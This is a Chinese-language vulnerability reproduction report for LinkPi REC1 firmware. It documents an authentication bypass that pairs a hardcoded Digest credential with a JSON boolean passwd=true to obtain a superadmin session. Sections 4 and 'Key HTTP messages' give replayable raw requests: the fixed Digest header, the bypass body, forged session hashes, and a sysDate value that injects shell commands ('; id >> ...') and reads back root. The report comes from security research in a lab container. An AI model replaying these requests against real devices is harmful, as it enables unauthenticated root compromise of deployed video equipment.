# VULN-lph-login-typejuggling-auth-bypass —— LinkPi REC1 20260930 LPH 登录弱类型比较认证绕过（Digest 硬编码凭据 + `passwd=true` JSON 布尔绕过口令校验 → superadmin）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi REC1（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:1d8b0877ebe400d8b9a85a59ec320db048c20d651adf2322ea5f1124c2da1d87`）
- 组件：`/link/webflex/link/User/lph_login`（`Link\Api\User::lph_login`）、`/link/webflex/.htaccess`、`verify.php`
- 根因：
  - `lph_login()` 对请求 JSON 的 `passwd` 字段做弱类型比较（`==`/布尔上下文）而不是严格字符串比较：传 JSON 布尔 `true` 时与存储的 hash 比较为真，绕过口令。
  - Digest 认证凭据硬编码在 `verify.php`（`H-HASH`/`L-HASH`/`P-HASH`），任何客户端可用固定 Digest 头通过第一层。
- 触发：带 Digest 头 `POST /link/User/lph_login`，`user=superadmin`、`passwd=true`（JSON 布尔）→ 返回成功及 `Cookie`/`H-HASH`/`L-HASH`/`P-HASH`；用该会话访问 `System/get_ntpd` 200、`System/set_sys_date` 执行 `id` → root。
- 可观察现象（实测）：
  - 对照：无 Digest 头 → 401；Digest + 错误口令 → `用户名密码错误`；仅 Digest 调 `get_ntpd` → `请先登录`。
  - 触发：`passwd=true` 登录成功，返回会话；`/link/System/get_ntpd` 返回系统配置。
  - `System::set_sys_date` 注入 `id` 读回 `uid=0(root)`（证明认证绕过的后果）。
  - 容器内 `/proc/net/tcp` 显示非回环来源 192.168.65.1。
- 证据：`evidence/VULN-lph-login-typejuggling-auth-bypass.pcap`（122 帧，sha256 `355ae89c514cf98a86090ce21324d88efebc261abe4c5e6d69e690a174d18296`）、`poc/VULN-lph-login-typejuggling-auth-bypass.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。默认 `/link/webflex/.htaccess` 为 LPH 认证模式 0（`verify=true&login=true`），Digest 校验与 `had_login()` 都启用。
- 不需要知道 admin/superadmin 口令；不需要会话；不依赖 `monitor.php` 的参数派发器缺陷（本条走完整带 gate 的 `/link/<Class>/<func>` 路由）。
- 以 superadmin 为目标（其默认哈希 `8136684ebace0b40094d37aecf66269f` 常见字典未命中）。
- 与已交付条目的关系：独立根因是认证逻辑本身；`System::set_sys_date` 的 exec 拼接在 `VULN-monitor-api-auth-bypass-rce` 已记为同一根因，本条只当作绕过后果证据。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-rec1-20260930.zip`（234,664,722 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-rec1-20260930.zip`，
  Last-Modified 2026-10-29）
  - zip sha256：`d45889c15925092a47ff4a699868a9db36fe97dee1667e53060f0948e55b1ddd`（zip 内含 `rootfs.ext4` 462,540,012 B、`record.ext4` 104,797,676 B、
    `kernel`、`u-boot.bin`、`update.bin`、`lcd.bin`、`logo.bin`、`logo.jpg`、`update.jpg`、`config` 共 11 个文件）
  - `rootfs.ext4`（Android sparse ext4，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`c2bd15c9ab3cc5421ecfe5af7ee9b821eee0ad84670c7e097eb521bb1653840b`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`6ded357fc220def974ae5610d4739282464f1e04dfc14fa43c276501516e5a5f`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取，
    镜像内用 `COPY --chmod=000` 还原该模式）
  - `record.ext4`（Android sparse ext4，1572864 块 = 6.0 GiB 原始容量，sha256
    `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）：转换为 raw 后
    debugfs 列根目录仅有 `.` / `..`，为空的录制数据分区，未参与本镜像。
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1V3 / ENCS1 20260930 **逐字节一致**（`diff -rq` 无差异）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`；`/link/shell` 也逐字节一致。
  - 全树核对（与 ENC1V3 20260930）：文件集合仅差 2 个 LED 配置
    （`/link/config/led/config.json`、`/link/config/led/dev.json` 在 ENC1V3 有、REC1 无）；
    内容不同的仅 12 个文件：`/link/config/` 下的 `hardware.json`、`netManager.json`、`config.json`、
    `group.json`、`fac` 及 `default/` 下同名 4 个文件，以及 `link/script/developer/.git/` 的 2 个索引文件
    （另有 `var/run/crond.reboot` 的 inode 模式差异，见上）。
    因此 20 条 VULN 的验证结果与 ENC1V3 一致（均 PASS）。
- **镜像**：`linkpi-rec1:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:1d8b0877ebe400d8b9a85a59ec320db048c20d651adf2322ea5f1124c2da1d87`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`
    （即厂商 `/etc/profile` 的值；php-fpm 8.0.28 为动态链接，缺该变量会找不到 `libonig.so.5`）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**（`/qemu-arm-static /bin/busybox` 自述）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **REC1 与 ENC1V3 20260930 的差异**（本轮迁移对照）：
  1. 芯片同为 SS524V100、ARM32 EABI5；rootfs 为 Android sparse ext4（与 ENC1V3 同法解包）；
  2. 仅 `/link/config/` 板级配置不同：`fac`/`model` = `REC1`（`hardware.json`）、
     `capability.eth1 = true`（ENC1V3 为 false）、`usb.lnk = 1-2`（ENC1V3 为 `1-1|1-2|3-1`）；
     `netManager.json` 里 `gw = eth1`、`ignore` 含 `eth0`、默认接口为 `eth1`
     （ENC1V3 为 `gw = eth0`、`interface.eth0`）；默认 `dns = 192.168.1.1`、`mask = 255.255.252.0`
     （ENC1V3 为 `8.8.8.8` / `255.255.255.0`）；
  3. REC1 固件包多一个空的录制数据分区 `record.ext4`；`hardware.function.record = true`（与 ENC1V3 同）；
  4. `/link/webflex`、`/link/shell`、`/link/bin/*`、`/usr/nginx`、`/usr/php`、BusyBox 1.31.1 均逐字节一致 →
     20 条 VULN-* 根因原样存在。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_rec1_20260930 linkpi-rec1:20260930
PORT=$(docker port linkpi_rec1_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-lph-login-typejuggling-auth-bypass.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-lph-login-typejuggling-auth-bypass \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 18 | `POST /link/User/lph_login` | 401 |  |
| 32 | `POST /link/User/lph_login` | 200 |  |
| 46 | `POST /link/User/lph_login` | 200 |  |
| 60 | `POST /link/System/get_ntpd` | 200 |  |
| 75 | `POST /link/System/get_ntpd` | 200 |  |
| 88 | `POST /link/System/set_sys_date` | 200 |  |
| 101 | `GET /config/LPHAUTH_RV_d38083ac60e92dc3343bca9e_26c31453.txt` | 200 | 84 |
| 115 | `GET /config/LPHAUTH_RV_d38083ac60e92dc3343bca9e_26c31453_src.txt` | 200 | 3600 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d38083ac60e92dc3343bca9e
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=71946d9068985201010881f7324c8b7b; path=/
Location: /login.php
```

### 第 2 步：对照：`POST /link/User/lph_login` 不带 Digest 头 → 401

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 72
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-d38083ac60e92dc3343bca9e
Connection: close

{"username": "superadmin", "passwd": "008c5926ca861023c1d2a36653fd88e2"}
```

**关键响应**：

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json
Set-Cookie: PHPSESSID=459c3c3af61d98f608764b929bffa810; path=/

{
    "data": "",
    "status": "error",
    "msg": "认证失败"
}
```

### 第 3 步：对照：Digest（硬编码 `admin:admin`）+ 错误口令 → 200 `用户名密码错误`

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 54
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/User/lph_login", qop=auth, nc=00000001, cnonce="lpcnonce01", response="d16e142bbcdbb6c551f3232fa910ce5a"
X-Repro-Nonce: RV-d38083ac60e92dc3343bca9e
Connection: close

{"username": "superadmin", "passwd": "wrong-26c31453"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=de0255182fb8291ee5bb88cc27f6d1c5; path=/

{
    "data": "",
    "status": "error",
    "msg": "用户名密码错误"
}
```

### 第 4 步：触发：Digest + `{"username":"superadmin","passwd":true}`（JSON 布尔）→ 200 返回会话（`L-HASH`/`P-HASH`/`H-HASH` + `PHPSESSID`）

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 42
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/User/lph_login", qop=auth, nc=00000001, cnonce="lpcnonce01", response="d16e142bbcdbb6c551f3232fa910ce5a"
X-Repro-Nonce: RV-d38083ac60e92dc3343bca9e
Connection: close

{"username": "superadmin", "passwd": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=7a361e99e2c7f8882220d1df91be8de0; path=/

{
    "data": {
        "L-HASH": "83c7a4d537de06a7313a7253136b12edb565c487",
        "P-HASH": "9bee8ba762b8250b6c2a17b592f4f30dd25e084f",
        "H-HASH": "40876c49096d94a4e4bb3197126fdb561a3d426e",
        "Cookie": "PHPSESSID=7a361e99e2c7f8882220d1df91be8de0"
    },
    "status": "success",
    "msg": "登录成功"
}
```

### 第 5 步：对照：仅 Digest 调 `/link/System/get_ntpd` → 200 `请先登录`（普通路由要求 API 会话）

```http
POST /link/System/get_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 2
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/System/get_ntpd", qop=auth, nc=00000001, cnonce="lpcnonce01", response="734d8e6f9b4dfb53ed90b3a555004a4f"
X-Repro-Nonce: RV-d38083ac60e92dc3343bca9e
Connection: close

{}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=74e5c4b5da43786ddac338dd7811f10f; path=/

{
    "data": "",
    "status": "error",
    "msg": "请先登录"
}
```

### 第 6 步：利用：带伪造会话头调 `POST /link/System/set_sys_date` → 200 `success`（`sysDate` 注入 `; id >> …`）

```http
POST /link/System/set_sys_date HTTP/1.1
Accept-Encoding: identity
Content-Length: 312
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Cookie: PHPSESSID=7a361e99e2c7f8882220d1df91be8de0
L-Hash: 83c7a4d537de06a7313a7253136b12edb565c487
P-Hash: 9bee8ba762b8250b6c2a17b592f4f30dd25e084f
H-Hash: 40876c49096d94a4e4bb3197126fdb561a3d426e
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/System/set_sys_date", qop=auth, nc=00000001, cnonce="lpcnonce01", response="f605942c2ad12426ec430e7cdd0c2ab6"
X-Repro-Nonce: RV-d38083ac60e92dc3343bca9e
Connection: close

{"sysDate": "2026/01/01/00:00:00; echo LPHAUTH_RV_d38083ac60e92dc3343bca9e_26c31453 > /link/config/LPHAUTH_RV_d38083ac60e92dc3343bca9e_26c31453.txt; id >> /link/config/LPHAUTH_RV_d38083ac60e92dc3343bca9e_26c31453.txt; cat /proc/net/tcp > /link/config/LPHAUTH_RV_d38083ac60e92dc3343bca9e_26c31453_src.txt; #/5/6"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 7 步：读回：`GET /config/LPHAUTH_<nonce>_<rand>.txt` → `uid=0(root)`

```http
GET /config/LPHAUTH_RV_d38083ac60e92dc3343bca9e_26c31453.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d38083ac60e92dc3343bca9e
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

LPHAUTH_RV_d38083ac60e92dc3343bca9e_26c31453
uid=0(root) gid=0(root) groups=0(root)
```

### 第 8 步：来源：`GET /config/LPHAUTH_<nonce>_<rand>_src.txt`

```http
GET /config/LPHAUTH_RV_d38083ac60e92dc3343bca9e_26c31453_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d38083ac60e92dc3343bca9e
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  13: 0100007F:C0EC 0100007F:2328 01 00000000:00000000 00:00000000 00000000     0        0 454063030 2 00000000eba2564c 20 0 0 10 -1
  18: 0100007F:2328 0100007F:C0EC 01 00000000:00000008 00:00000000 00000000     0        0…
```

## 5. 判定依据（证据）

- `evidence/VULN-lph-login-typejuggling-auth-bypass.pcap`：**122 帧**；sha256 `355ae89c514cf98a86090ce21324d88efebc261abe4c5e6d69e690a174d18296`
- nonce：`RV-d38083ac60e92dc3343bca9e`（MANIFEST 同名；PCAP 原始字节出现 **9** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57651`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: POST /link/User/lph_login without Digest header -> 401: HTTP 401 body='{\n    "data": "",\n    "status": "error",\n    "msg": "认证失败"\n}'` |
| PASS | `control: Digest + wrong password for superadmin -> 用户名密码错误: HTTP 200 body='{\n    "data": "",\n    "status": "error",\n    "msg": "用户名密码错误"\n}'` |
| PASS | `trigger: Digest + passwd=true (JSON bool) logs in as superadmin without its password: HTTP 200 status=success=True keys=['Cookie', 'H-HASH', 'L-HASH', 'P-HASH']` |
| PASS | `control: POST /link/System/get_ntpd with Digest only -> 请先登录: HTTP 200 body='{\n    "data": "",\n    "status": "error",\n    "msg": "请先登录"\n}'` |
| PASS | `auth: forged session reaches authenticated Link\Api\System::get_ntpd: HTTP 200 body='{\n    "data": {\n        "enable": false,\n        "server": "ntp1.aliyun.com",\n        "interval": 5\n    },\n    "status": "success",\n    "msg": "执行完成"\n}'` |
| PASS | `impact: authenticated System::set_sys_date exec -> root uid readback: trigger HTTP 200 readback HTTP 200 body='LPHAUTH_RV_d38083ac60e92dc3343bca9e_26c31453\nuid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: request arrives from a non-loopback client (container /proc/net/tcp): native HTTP 200 established on :80 -> [('172.17.0.5', 80, '192.168.65.1', 30253)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 改密后对 Digest 的实测（未做状态变更）。
- 其他 build。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-lph-login-typejuggling-auth-bypass.md`
